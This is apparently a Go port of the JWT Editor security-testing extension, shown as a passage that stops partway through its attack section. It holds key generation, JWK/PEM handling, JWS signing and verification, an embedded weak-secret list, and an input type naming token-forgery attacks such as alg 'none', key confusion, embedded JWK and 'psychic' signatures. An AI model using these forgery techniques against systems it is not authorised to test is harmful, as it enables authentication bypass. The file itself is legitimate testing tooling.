package main

// R79 P64 — JWT Editor core: the cryptography, the token model and the JWS attacks the upstream
// extension (PortSwigger/jwt-editor 2.6.2, com.blackberry.jwteditor) implements, ported to Go with
// the standard library only. Sources: model/jose/{JWS,JOSEObjectFinder,JWSFactory,JWSSignerFactory},
// model/keys/{JWKKeyFactory,RSAJWKKey,ECJWKKey,OctetSequenceKeyJWKKey,OctetKeyPairJWKKey},
// operations/{Attacks,HmacKeyConfusionAttack}, operations/weak/{WeakSecretTester,WeakSecrets},
// pem/{JWKToPemConverterFactory,PemWriter}.
//
// Supported algorithms: HS256/384/512, RS256/384/512, PS256/384/512, ES256/384/512, EdDSA.
// Key types: oct (HMAC/AES), RSA, EC (P-256/384/521), OKP (Ed25519).

import (
	"bytes"
	"compress/gzip"
	"crypto"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/x509"
	_ "embed"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"
)

//go:embed jwt_secrets.txt.gz
var jwtSecretsGz []byte

// ---- base64url ----

func jwtB64uEnc(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func jwtB64uDec(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	s = strings.TrimRight(s, "=")
	return base64.RawURLEncoding.DecodeString(s)
}

// ---- key model ----

type JWTKey struct {
	ID         string `json:"id"`
	Name       string `json:"name"`
	Kind       string `json:"kind"` // oct | rsa | ec | ed25519
	Kty        string `json:"kty"`  // JWK kty: oct | RSA | EC | OKP
	Crv        string `json:"crv"`  // P-256 | P-384 | P-521 | Ed25519 ("" for oct/RSA)
	Bits       int    `json:"bits"`
	Alg        string `json:"alg"`    // the algorithm this key signs with by default
	PublicOnly bool   `json:"public"` // verification-only key (no private material)
	PublicPEM  string `json:"publicPem"`
	PrivatePEM string `json:"privatePem,omitempty"` // PKCS#8 PEM (oct: the OCTET KEY block) — stored in the project, never in a JWTKeyView
	CreatedAt  int64  `json:"createdAt"`
}

var jwtKeyKindAlg = map[string]string{"oct": "HS256", "rsa": "RS256", "ec": "ES256", "ed25519": "EdDSA"}

func jwtRandomID() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return "k" + hex.EncodeToString(b)
}

// jwtGenerateKey creates a key of the requested kind. oct takes bits as the symmetric secret length
// (128/256/384/512), rsa 2048/4096, ec 256/384/521, ed25519 ignores bits.
func jwtGenerateKey(kind string, bits int) (JWTKey, error) {
	kind = strings.ToLower(strings.TrimSpace(kind))
	k := JWTKey{ID: jwtRandomID(), Name: "", CreatedAt: time.Now().Unix(), Kind: kind}
	switch kind {
	case "oct":
		if bits <= 0 {
			bits = 256
		}
		if bits%8 != 0 || bits < 64 || bits > 1024 {
			return k, fmt.Errorf("oct key size must be 64..1024 bits in 8-bit steps, got %d", bits)
		}
		secret := make([]byte, bits/8)
		if _, err := rand.Read(secret); err != nil {
			return k, err
		}
		k.Kty = "oct"
		k.Bits = bits
		switch {
		case bits >= 512:
			k.Alg = "HS512"
		case bits >= 384:
			k.Alg = "HS384"
		default:
			k.Alg = "HS256"
		}
		// symmetric keys have no PEM: the secret is stored as a PKCS#8-less "oct" PEM block so the
		// PrivatePEM field is the single secret slot for every key kind.
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "OCTET KEY", Bytes: secret}))
		k.PublicPEM = ""
		k.Name = fmt.Sprintf("oct-%d", bits)
	case "rsa":
		if bits <= 0 {
			bits = 2048
		}
		if bits < 2048 || bits > 8192 {
			return k, fmt.Errorf("rsa key size must be 2048..8192 bits, got %d", bits)
		}
		pk, err := rsa.GenerateKey(rand.Reader, bits)
		if err != nil {
			return k, err
		}
		der, err := x509.MarshalPKCS8PrivateKey(pk)
		if err != nil {
			return k, err
		}
		pub, err := x509.MarshalPKIXPublicKey(&pk.PublicKey)
		if err != nil {
			return k, err
		}
		k.Kty = "RSA"
		k.Bits = bits
		k.Alg = "RS256"
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pub}))
		k.Name = fmt.Sprintf("rsa-%d", bits)
	case "ec":
		if bits <= 0 {
			bits = 256
		}
		var curve elliptic.Curve
		var crv, alg string
		switch bits {
		case 256:
			curve, crv, alg = elliptic.P256(), "P-256", "ES256"
		case 384:
			curve, crv, alg = elliptic.P384(), "P-384", "ES384"
		case 521:
			curve, crv, alg = elliptic.P521(), "P-521", "ES512"
		default:
			return k, fmt.Errorf("ec curve must be 256, 384 or 521 (P-256/P-384/P-521), got %d", bits)
		}
		pk, err := ecdsa.GenerateKey(curve, rand.Reader)
		if err != nil {
			return k, err
		}
		der, err := x509.MarshalPKCS8PrivateKey(pk)
		if err != nil {
			return k, err
		}
		pub, err := x509.MarshalPKIXPublicKey(&pk.PublicKey)
		if err != nil {
			return k, err
		}
		k.Kty = "EC"
		k.Crv = crv
		k.Bits = bits
		k.Alg = alg
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pub}))
		k.Name = fmt.Sprintf("ec-%s", crv)
	case "ed25519", "okp":
		k.Kind = "ed25519"
		pub, priv, err := ed25519.GenerateKey(rand.Reader)
		if err != nil {
			return k, err
		}
		der, err := x509.MarshalPKCS8PrivateKey(priv)
		if err != nil {
			return k, err
		}
		pubDER, err := x509.MarshalPKIXPublicKey(pub)
		if err != nil {
			return k, err
		}
		k.Kty = "OKP"
		k.Crv = "Ed25519"
		k.Bits = 256
		k.Alg = "EdDSA"
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER}))
		k.Name = "ed25519"
	default:
		return k, fmt.Errorf("unknown key kind %q — use oct, rsa, ec or ed25519", kind)
	}
	return k, nil
}

// jwtOctSecret returns the raw symmetric secret of an oct key.
func jwtOctSecret(k JWTKey) ([]byte, error) {
	if k.Kty != "oct" {
		return nil, fmt.Errorf("key %s is not a symmetric (oct) key", k.ID)
	}
	blk, _ := pem.Decode([]byte(k.PrivatePEM))
	if blk == nil {
		return nil, errors.New("oct key has no secret material")
	}
	return blk.Bytes, nil
}

// jwtParsePrivate decodes a key's private material (RSA, EC or Ed25519).
func jwtParsePrivate(k JWTKey) (crypto.Signer, error) {
	blk, _ := pem.Decode([]byte(k.PrivatePEM))
	if blk == nil {
		return nil, errors.New("key has no private material")
	}
	if blk.Type == "OCTET KEY" {
		return nil, errors.New("symmetric (oct) keys are not crypto.Signer implementations — use the HMAC path")
	}
	var priv any
	var err error
	switch blk.Type {
	case "PRIVATE KEY":
		priv, err = x509.ParsePKCS8PrivateKey(blk.Bytes)
	case "RSA PRIVATE KEY":
		priv, err = x509.ParsePKCS1PrivateKey(blk.Bytes)
	case "EC PRIVATE KEY":
		priv, err = x509.ParseECPrivateKey(blk.Bytes)
	default:
		return nil, fmt.Errorf("unsupported private key PEM block %q", blk.Type)
	}
	if err != nil {
		return nil, err
	}
	s, ok := priv.(crypto.Signer)
	if !ok {
		return nil, errors.New("key is not a signer")
	}
	return s, nil
}

// jwtParsePublic returns the verification-only public key of any key kind.
func jwtParsePublic(k JWTKey) (crypto.PublicKey, error) {
	if k.Kty == "oct" {
		return nil, errors.New("symmetric (oct) keys verify with the HMAC path")
	}
	pubText := k.PublicPEM
	if pubText == "" && k.PrivatePEM != "" {
		s, err := jwtParsePrivate(k)
		if err != nil {
			return nil, err
		}
		return s.Public(), nil
	}
	blk, _ := pem.Decode([]byte(pubText))
	if blk == nil {
		return nil, errors.New("key has no public material")
	}
	switch blk.Type {
	case "PUBLIC KEY":
		return x509.ParsePKIXPublicKey(blk.Bytes)
	case "RSA PUBLIC KEY":
		return x509.ParsePKCS1PublicKey(blk.Bytes)
	case "CERTIFICATE":
		c, err := x509.ParseCertificate(blk.Bytes)
		if err != nil {
			return nil, err
		}
		return c.PublicKey, nil
	default:
		return nil, fmt.Errorf("unsupported public key PEM block %q", blk.Type)
	}
}

// jwtPublicPEM returns the public key PEM for a key (RSA/EC/Ed25519), format=PKIX.
func jwtPublicPEM(k JWTKey) (string, error) {
	if k.PublicPEM != "" {
		return k.PublicPEM, nil
	}
	pub, err := jwtParsePublic(k)
	if err != nil {
		return "", err
	}
	der, err := x509.MarshalPKIXPublicKey(pub)
	if err != nil {
		return "", err
	}
	return string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})), nil
}

// ---- JWK export / import ----

// jwtJWK renders a key as a JWK (map). includePrivate adds the private parameters.
func jwtJWK(k JWTKey, includePrivate bool) (map[string]any, error) {
	jwk := map[string]any{"kty": k.Kty}
	if k.Alg != "" {
		jwk["alg"] = k.Alg
	}
	if k.ID != "" {
		jwk["kid"] = k.ID
	}
	switch k.Kty {
	case "oct":
		// a symmetric key has no public half: the JWK always carries "k" (upstream's
		// OctetSequenceKeyJWKKey renders k for the key it holds).
		secret, err := jwtOctSecret(k)
		if err != nil {
			return nil, err
		}
		jwk["k"] = jwtB64uEnc(secret)
	case "RSA":
		var pk *rsa.PrivateKey
		if includePrivate {
			s, err := jwtParsePrivate(k)
			if err != nil {
				return nil, err
			}
			rk, ok := s.(*rsa.PrivateKey)
			if !ok {
				return nil, errors.New("RSA key material does not parse as an RSA private key")
			}
			pk = rk
		} else {
			pub, err := jwtParsePublic(k)
			if err != nil {
				return nil, err
			}
			rpub, ok := pub.(*rsa.PublicKey)
			if !ok {
				return nil, errors.New("RSA key material does not parse as an RSA public key")
			}
			jwk["n"] = jwtB64uEnc(rpub.N.Bytes())
			jwk["e"] = jwtB64uEnc(big.NewInt(int64(rpub.E)).Bytes())
			return jwk, nil
		}
		jwk["n"] = jwtB64uEnc(pk.N.Bytes())
		jwk["e"] = jwtB64uEnc(big.NewInt(int64(pk.E)).Bytes())
		if pk.D != nil {
			jwk["d"] = jwtB64uEnc(pk.D.Bytes())
		}
		if len(pk.Primes) == 2 {
			p, q := pk.Primes[0], pk.Primes[1]
			jwk["p"] = jwtB64uEnc(p.Bytes())
			jwk["q"] = jwtB64uEnc(q.Bytes())
			dp := new(big.Int).Mod(pk.D, new(big.Int).Sub(p, big.NewInt(1)))
			dq := new(big.Int).Mod(pk.D, new(big.Int).Sub(q, big.NewInt(1)))
			qinv := new(big.Int).ModInverse(q, p)
			if dp != nil {
				jwk["dp"] = jwtB64uEnc(dp.Bytes())
			}
			if dq != nil {
				jwk["dq"] = jwtB64uEnc(dq.Bytes())
			}
			if qinv != nil {
				jwk["qi"] = jwtB64uEnc(qinv.Bytes())
			}
		}
	case "EC":
		var pub *ecdsa.PublicKey
		if includePrivate {
			s, err := jwtParsePrivate(k)
			if err != nil {
				return nil, err
			}
			ek, ok := s.(*ecdsa.PrivateKey)
			if !ok {
				return nil, errors.New("EC key material does not parse as an EC private key")
			}
			pub = &ek.PublicKey
			size := (ek.Curve.Params().BitSize + 7) / 8
			jwk["crv"] = jwtCurveName(ek.Curve)
			jwk["x"] = jwtB64uEnc(padBytes(ek.X.Bytes(), size))
			jwk["y"] = jwtB64uEnc(padBytes(ek.Y.Bytes(), size))
			jwk["d"] = jwtB64uEnc(padBytes(ek.D.Bytes(), size))
			return jwk, nil
		}
		kp, err := jwtParsePublic(k)
		if err != nil {
			return nil, err
		}
		ep, ok := kp.(*ecdsa.PublicKey)
		if !ok {
			return nil, errors.New("EC key material does not parse as an EC public key")
		}
		pub = ep
		size := (pub.Curve.Params().BitSize + 7) / 8
		jwk["crv"] = jwtCurveName(pub.Curve)
		jwk["x"] = jwtB64uEnc(padBytes(pub.X.Bytes(), size))
		jwk["y"] = jwtB64uEnc(padBytes(pub.Y.Bytes(), size))
	case "OKP":
		if includePrivate {
			s, err := jwtParsePrivate(k)
			if err != nil {
				return nil, err
			}
			ek, ok := s.(ed25519.PrivateKey)
			if !ok {
				return nil, errors.New("OKP key material is not an Ed25519 private key")
			}
			jwk["crv"] = "Ed25519"
			jwk["x"] = jwtB64uEnc(ek.Public().(ed25519.PublicKey))
			jwk["d"] = jwtB64uEnc(ek.Seed())
			return jwk, nil
		}
		kp, err := jwtParsePublic(k)
		if err != nil {
			return nil, err
		}
		ek, ok := kp.(ed25519.PublicKey)
		if !ok {
			return nil, errors.New("OKP public key material is not Ed25519")
		}
		jwk["crv"] = "Ed25519"
		jwk["x"] = jwtB64uEnc(ek)
	default:
		return nil, fmt.Errorf("cannot render kty %q as a JWK", k.Kty)
	}
	return jwk, nil
}

func jwtCurveName(c elliptic.Curve) string {
	switch c {
	case elliptic.P256():
		return "P-256"
	case elliptic.P384():
		return "P-384"
	case elliptic.P521():
		return "P-521"
	}
	return ""
}

func padBytes(b []byte, size int) []byte {
	if len(b) >= size {
		return b
	}
	out := make([]byte, size)
	copy(out[size-len(b):], b)
	return out
}

// jwtKeyFromJWK imports a JWK document (public or private).
func jwtKeyFromJWK(raw string) (JWTKey, error) {
	var m map[string]any
	if err := json.Unmarshal([]byte(raw), &m); err != nil {
		return JWTKey{}, fmt.Errorf("JWK is not valid JSON: %v", err)
	}
	str := func(k string) string {
		if v, ok := m[k].(string); ok {
			return v
		}
		return ""
	}
	k := JWTKey{ID: str("kid"), CreatedAt: time.Now().Unix(), Kty: strings.ToUpper(str("kty"))}
	if k.ID == "" {
		k.ID = jwtRandomID()
	}
	k.Alg = str("alg")
	switch k.Kty {
	case "OCT":
		secret, err := jwtB64uDec(str("k"))
		if err != nil || len(secret) == 0 {
			return k, errors.New("oct JWK needs a base64url \"k\" value")
		}
		k.Kind, k.Kty, k.Bits = "oct", "oct", len(secret)*8
		if k.Alg == "" {
			k.Alg = "HS256"
		}
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "OCTET KEY", Bytes: secret}))
	case "RSA":
		nb, err := jwtB64uDec(str("n"))
		if err != nil || len(nb) == 0 {
			return k, errors.New("RSA JWK needs a base64url \"n\" value")
		}
		eb, err := jwtB64uDec(str("e"))
		if err != nil || len(eb) == 0 {
			return k, errors.New("RSA JWK needs a base64url \"e\" value")
		}
		e := int(new(big.Int).SetBytes(eb).Int64())
		pub := &rsa.PublicKey{N: new(big.Int).SetBytes(nb), E: e}
		k.Kind, k.Kty, k.Bits = "rsa", "RSA", pub.N.BitLen()
		if k.Alg == "" {
			k.Alg = "RS256"
		}
		pubDER, _ := x509.MarshalPKIXPublicKey(pub)
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER}))
		if d := str("d"); d != "" {
			db, err := jwtB64uDec(d)
			if err != nil {
				return k, errors.New("RSA JWK \"d\" is not base64url")
			}
			priv := &rsa.PrivateKey{PublicKey: *pub, D: new(big.Int).SetBytes(db)}
			if p, q := str("p"), str("q"); p != "" && q != "" {
				pb, _ := jwtB64uDec(p)
				qb, _ := jwtB64uDec(q)
				priv.Primes = []*big.Int{new(big.Int).SetBytes(pb), new(big.Int).SetBytes(qb)}
				priv.Precompute()
			}
			if err := priv.Validate(); err != nil {
				return k, fmt.Errorf("RSA private key from JWK is invalid: %v", err)
			}
			der, err := x509.MarshalPKCS8PrivateKey(priv)
			if err != nil {
				return k, err
			}
			k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		} else {
			k.PublicOnly = true
		}
	case "EC":
		var curve elliptic.Curve
		switch str("crv") {
		case "P-256":
			curve = elliptic.P256()
		case "P-384":
			curve = elliptic.P384()
		case "P-521":
			curve = elliptic.P521()
		default:
			return k, fmt.Errorf("EC JWK curve %q is not supported (P-256, P-384, P-521)", str("crv"))
		}
		xb, err := jwtB64uDec(str("x"))
		yb, err2 := jwtB64uDec(str("y"))
		if err != nil || err2 != nil || len(xb) == 0 || len(yb) == 0 {
			return k, errors.New("EC JWK needs base64url \"x\" and \"y\" values")
		}
		pub := &ecdsa.PublicKey{Curve: curve, X: new(big.Int).SetBytes(xb), Y: new(big.Int).SetBytes(yb)}
		k.Kind, k.Kty, k.Crv, k.Bits = "ec", "EC", str("crv"), curve.Params().BitSize
		if k.Alg == "" {
			switch str("crv") {
			case "P-384":
				k.Alg = "ES384"
			case "P-521":
				k.Alg = "ES512"
			default:
				k.Alg = "ES256"
			}
		}
		pubDER, _ := x509.MarshalPKIXPublicKey(pub)
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER}))
		if d := str("d"); d != "" {
			db, err := jwtB64uDec(d)
			if err != nil {
				return k, errors.New("EC JWK \"d\" is not base64url")
			}
			priv := &ecdsa.PrivateKey{PublicKey: *pub, D: new(big.Int).SetBytes(db)}
			der, err := x509.MarshalPKCS8PrivateKey(priv)
			if err != nil {
				return k, err
			}
			k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		} else {
			k.PublicOnly = true
		}
	case "OKP":
		if str("crv") != "Ed25519" {
			return k, fmt.Errorf("OKP JWK curve %q is not supported (Ed25519 only)", str("crv"))
		}
		xb, err := jwtB64uDec(str("x"))
		if err != nil || len(xb) != ed25519.PublicKeySize {
			return k, errors.New("OKP JWK needs a base64url \"x\" of 32 bytes")
		}
		k.Kind, k.Kty, k.Crv, k.Bits, k.Alg = "ed25519", "OKP", "Ed25519", 256, "EdDSA"
		pubDER, _ := x509.MarshalPKIXPublicKey(ed25519.PublicKey(xb))
		k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER}))
		if d := str("d"); d != "" {
			db, err := jwtB64uDec(d)
			if err != nil || len(db) != ed25519.SeedSize {
				return k, errors.New("OKP JWK \"d\" must be a base64url 32-byte seed")
			}
			priv := ed25519.NewKeyFromSeed(db)
			der, err := x509.MarshalPKCS8PrivateKey(priv)
			if err != nil {
				return k, err
			}
			k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
		} else {
			k.PublicOnly = true
		}
	default:
		return k, fmt.Errorf("unsupported JWK kty %q (oct, RSA, EC, OKP)", k.Kty)
	}
	if k.Name == "" {
		k.Name = fmt.Sprintf("%s-%d", strings.ToLower(k.Kind), k.Bits)
	}
	return k, nil
}

// jwtKeyFromPEM imports a PEM private/public key (PKCS#8, PKCS#1, SEC1, PKIX, certificate).
func jwtKeyFromPEM(raw string) (JWTKey, error) {
	blk, _ := pem.Decode([]byte(strings.TrimSpace(raw)))
	if blk == nil {
		return JWTKey{}, errors.New("no PEM block found — paste a PEM key or certificate")
	}
	k := JWTKey{ID: jwtRandomID(), CreatedAt: time.Now().Unix()}
	var priv any
	var pub crypto.PublicKey
	var err error
	switch blk.Type {
	case "PRIVATE KEY":
		priv, err = x509.ParsePKCS8PrivateKey(blk.Bytes)
	case "RSA PRIVATE KEY":
		priv, err = x509.ParsePKCS1PrivateKey(blk.Bytes)
	case "EC PRIVATE KEY":
		priv, err = x509.ParseECPrivateKey(blk.Bytes)
	case "PUBLIC KEY":
		pub, err = x509.ParsePKIXPublicKey(blk.Bytes)
	case "RSA PUBLIC KEY":
		pub, err = x509.ParsePKCS1PublicKey(blk.Bytes)
	case "CERTIFICATE":
		var cert *x509.Certificate
		cert, err = x509.ParseCertificate(blk.Bytes)
		if err == nil {
			pub = cert.PublicKey
		}
	default:
		return k, fmt.Errorf("unsupported PEM block %q", blk.Type)
	}
	if err != nil {
		return k, fmt.Errorf("cannot parse %s: %v", blk.Type, err)
	}
	if priv != nil {
		s, ok := priv.(crypto.Signer)
		if !ok {
			return k, errors.New("that private key type cannot sign JWTs")
		}
		pub = s.Public()
		der, err := x509.MarshalPKCS8PrivateKey(priv)
		if err != nil {
			return k, err
		}
		k.PrivatePEM = string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
	} else {
		k.PublicOnly = true
	}
	switch p := pub.(type) {
	case *rsa.PublicKey:
		k.Kind, k.Kty, k.Bits, k.Alg = "rsa", "RSA", p.N.BitLen(), "RS256"
	case *ecdsa.PublicKey:
		k.Kind, k.Kty, k.Crv, k.Bits = "ec", "EC", jwtCurveName(p.Curve), p.Curve.Params().BitSize
		switch k.Crv {
		case "P-384":
			k.Alg = "ES384"
		case "P-521":
			k.Alg = "ES512"
		default:
			k.Alg = "ES256"
		}
	case ed25519.PublicKey:
		k.Kind, k.Kty, k.Crv, k.Bits, k.Alg = "ed25519", "OKP", "Ed25519", 256, "EdDSA"
	default:
		return k, fmt.Errorf("unsupported public key type %T", pub)
	}
	pubDER, err := x509.MarshalPKIXPublicKey(pub)
	if err != nil {
		return k, err
	}
	k.PublicPEM = string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER}))
	k.Name = fmt.Sprintf("%s-%d", strings.ToLower(k.Kind), k.Bits)
	if k.PublicOnly {
		k.Name += "-public"
	}
	return k, nil
}

// ---- signing / verification ----

var jwtHashes = map[string]crypto.Hash{
	"256": crypto.SHA256, "384": crypto.SHA384, "512": crypto.SHA512,
}

func jwtHashFor(alg string) (crypto.Hash, string, bool) {
	for _, prefix := range []string{"HS", "RS", "PS", "ES"} {
		if strings.HasPrefix(alg, prefix) {
			if h, ok := jwtHashes[strings.TrimPrefix(alg, prefix)]; ok {
				return h, prefix, true
			}
		}
	}
	if alg == "EdDSA" {
		return 0, "EdDSA", true
	}
	return 0, "", false
}

func jwtDigest(h crypto.Hash, msg []byte) []byte {
	switch h {
	case crypto.SHA256:
		s := sha256.Sum256(msg)
		return s[:]
	case crypto.SHA384:
		s := sha512.Sum384(msg)
		return s[:]
	case crypto.SHA512:
		s := sha512.Sum512(msg)
		return s[:]
	}
	return nil
}

// jwtSignRaw signs the signing input "headerB64.payloadB64" and returns the raw signature bytes.
func jwtSignRaw(k JWTKey, alg string, signingInput []byte) ([]byte, error) {
	h, prefix, ok := jwtHashFor(alg)
	if !ok {
		return nil, fmt.Errorf("unsupported JWS algorithm %q", alg)
	}
	if prefix == "HS" {
		secret, err := jwtOctSecret(k)
		if err != nil {
			return nil, fmt.Errorf("%s needs an oct (symmetric) key: %v", alg, err)
		}
		mac := hmac.New(h.New, secret)
		mac.Write(signingInput)
		return mac.Sum(nil), nil
	}
	if k.PublicOnly {
		return nil, fmt.Errorf("%s needs private key material — key %s is public only", alg, k.ID)
	}
	signer, err := jwtParsePrivate(k)
	if err != nil {
		return nil, fmt.Errorf("%s needs an asymmetric private key: %v", alg, err)
	}
	if prefix == "EdDSA" {
		ek, ok := signer.(ed25519.PrivateKey)
		if !ok {
			return nil, errors.New("EdDSA needs an Ed25519 key")
		}
		return ed25519.Sign(ek, signingInput), nil
	}
	digest := jwtDigest(h, signingInput)
	switch prefix {
	case "RS":
		rk, ok := signer.(*rsa.PrivateKey)
		if !ok {
			return nil, errors.New(alg + " needs an RSA key")
		}
		return rsa.SignPKCS1v15(rand.Reader, rk, h, digest)
	case "PS":
		rk, ok := signer.(*rsa.PrivateKey)
		if !ok {
			return nil, errors.New(alg + " needs an RSA key")
		}
		return rsa.SignPSS(rand.Reader, rk, h, digest, &rsa.PSSOptions{SaltLength: h.Size(), Hash: h})
	case "ES":
		ek, ok := signer.(*ecdsa.PrivateKey)
		if !ok {
			return nil, errors.New(alg + " needs an EC key")
		}
		r, s, err := ecdsa.Sign(rand.Reader, ek, digest)
		if err != nil {
			return nil, err
		}
		size := (ek.Curve.Params().BitSize + 7) / 8
		out := make([]byte, 2*size)
		copy(out[size-len(r.Bytes()):size], r.Bytes())
		copy(out[2*size-len(s.Bytes()):], s.Bytes())
		return out, nil
	}
	return nil, fmt.Errorf("unsupported JWS algorithm %q", alg)
}

// jwtVerifyRaw checks a raw signature over the signing input.
func jwtVerifyRaw(k JWTKey, alg string, signingInput, sig []byte) error {
	h, prefix, ok := jwtHashFor(alg)
	if !ok {
		return fmt.Errorf("unsupported JWS algorithm %q", alg)
	}
	if prefix == "HS" {
		secret, err := jwtOctSecret(k)
		if err != nil {
			return fmt.Errorf("%s verification needs an oct key: %v", alg, err)
		}
		mac := hmac.New(h.New, secret)
		mac.Write(signingInput)
		if !hmac.Equal(mac.Sum(nil), sig) {
			return errors.New("HMAC signature does not match")
		}
		return nil
	}
	pub, err := jwtParsePublic(k)
	if err != nil {
		return err
	}
	if prefix == "EdDSA" {
		ek, ok := pub.(ed25519.PublicKey)
		if !ok {
			return errors.New("EdDSA needs an Ed25519 key")
		}
		if !ed25519.Verify(ek, signingInput, sig) {
			return errors.New("EdDSA signature does not match")
		}
		return nil
	}
	digest := jwtDigest(h, signingInput)
	switch prefix {
	case "RS":
		rk, ok := pub.(*rsa.PublicKey)
		if !ok {
			return errors.New(alg + " verification needs an RSA key")
		}
		if err := rsa.VerifyPKCS1v15(rk, h, digest, sig); err != nil {
			return errors.New("RSA signature does not match")
		}
		return nil
	case "PS":
		rk, ok := pub.(*rsa.PublicKey)
		if !ok {
			return errors.New(alg + " verification needs an RSA key")
		}
		if err := rsa.VerifyPSS(rk, h, digest, sig, &rsa.PSSOptions{SaltLength: rsa.PSSSaltLengthAuto, Hash: h}); err != nil {
			return errors.New("RSA-PSS signature does not match")
		}
		return nil
	case "ES":
		ek, ok := pub.(*ecdsa.PublicKey)
		if !ok {
			return errors.New(alg + " verification needs an EC key")
		}
		size := (ek.Curve.Params().BitSize + 7) / 8
		if len(sig) != 2*size {
			return fmt.Errorf("ES signature must be %d bytes, got %d", 2*size, len(sig))
		}
		r := new(big.Int).SetBytes(sig[:size])
		s := new(big.Int).SetBytes(sig[size:])
		if !ecdsa.Verify(ek, digest, r, s) {
			return errors.New("ECDSA signature does not match")
		}
		return nil
	}
	return fmt.Errorf("unsupported JWS algorithm %q", alg)
}

// ---- token model ----

type JWTParts struct {
	Raw          string `json:"raw"`
	Kind         string `json:"kind"` // JWS | JWE
	HeaderB64    string `json:"headerB64"`
	PayloadB64   string `json:"payloadB64"`
	SignatureB64 string `json:"signatureB64"`
	HeaderJSON   string `json:"headerJson"`
	PayloadJSON  string `json:"payloadJson"`
	Alg          string `json:"alg"`
	Typ          string `json:"typ"`
	SignatureHex string `json:"signatureHex"`
	Error        string `json:"error"`
}

var jwtTokenRe = regexp.MustCompile(`eyJ[A-Za-z0-9_\-]{2,}\.[A-Za-z0-9_\-]{2,}(?:\.[A-Za-z0-9_\-]*)?`)

// jwtFindTokens returns the distinct compact JWT/JWE strings found in a text, longest first.
func jwtFindTokens(text string) []string {
	seen := map[string]bool{}
	out := []string{}
	for _, m := range jwtTokenRe.FindAllString(text, -1) {
		if len(m) < 16 || seen[m] {
			continue
		}
		seen[m] = true
		out = append(out, m)
	}
	return out
}

// jwtParse splits and decodes a compact JWS (3 parts) or JWE (5 parts).
func jwtParse(raw string) JWTParts {
	p := JWTParts{Raw: strings.TrimSpace(raw)}
	parts := strings.Split(p.Raw, ".")
	if len(parts) < 2 {
		p.Error = "not a compact JWT — expected header.payload.signature"
		return p
	}
	if len(parts) == 5 {
		p.Kind = "JWE"
	} else {
		p.Kind = "JWS"
	}
	p.HeaderB64 = parts[0]
	p.PayloadB64 = parts[1]
	if len(parts) >= 3 {
		p.SignatureB64 = parts[2]
	}
	hb, err := jwtB64uDec(p.HeaderB64)
	if err != nil {
		p.Error = "header is not base64url: " + err.Error()
		return p
	}
	p.HeaderJSON = string(hb)
	var hdr map[string]any
	if err := json.Unmarshal(hb, &hdr); err == nil {
		if v, ok := hdr["alg"].(string); ok {
			p.Alg = v
		}
		if v, ok := hdr["typ"].(string); ok {
			p.Typ = v
		}
	}
	if p.Kind == "JWS" {
		if pb, err := jwtB64uDec(p.PayloadB64); err == nil {
			p.PayloadJSON = string(pb)
		} else {
			p.Error = "payload is not base64url: " + err.Error()
		}
		if sig, err := jwtB64uDec(p.SignatureB64); err == nil {
			p.SignatureHex = hex.EncodeToString(sig)
		}
	}
	return p
}

// jwtCompactJSON strips whitespace from a JSON document (JWT Editor's "Compact JSON").
func jwtCompactJSON(s string) string {
	var buf bytes.Buffer
	if err := json.Compact(&buf, []byte(s)); err != nil {
		return strings.TrimSpace(s)
	}
	return buf.String()
}

// jwtPrettyJSON indents a JSON document (JWT Editor's "Format JSON").
func jwtPrettyJSON(s string) string {
	var buf bytes.Buffer
	if err := json.Indent(&buf, []byte(strings.TrimSpace(s)), "", "  "); err != nil {
		return strings.TrimSpace(s)
	}
	return buf.String()
}

// jwtBuildHeader merges overrides into the original header JSON object and returns the JSON text.
func jwtBuildHeader(headerJSON string, overrides map[string]any) string {
	hdr := map[string]any{}
	_ = json.Unmarshal([]byte(headerJSON), &hdr)
	if hdr == nil {
		hdr = map[string]any{}
	}
	for k, v := range overrides {
		if v == nil {
			delete(hdr, k)
			continue
		}
		hdr[k] = v
	}
	b, err := json.Marshal(hdr)
	if err != nil {
		return headerJSON
	}
	return string(b)
}

// ---- attacks (operations/Attacks.java + operations/HmacKeyConfusionAttack.java) ----

type JWTAttackInput struct {
	Token string `json:"token"`
	Kind  string `json:"kind"`  // none | strip | empty-key | key-confusion | embedded-jwk | psychic | jku | x5u | kid
	Alg   string `json:"alg"`   // alg override / variant spelling ("none" | "None" | "NONE")
	KeyID string `json:"keyId"` // key for embedded-jwk and the public key for key-confusion
	Param string `json:"param"` // jku/x5u host, kid value, or "crlf" newline strategy for key-confusion
}

type JWTAttackResult struct {
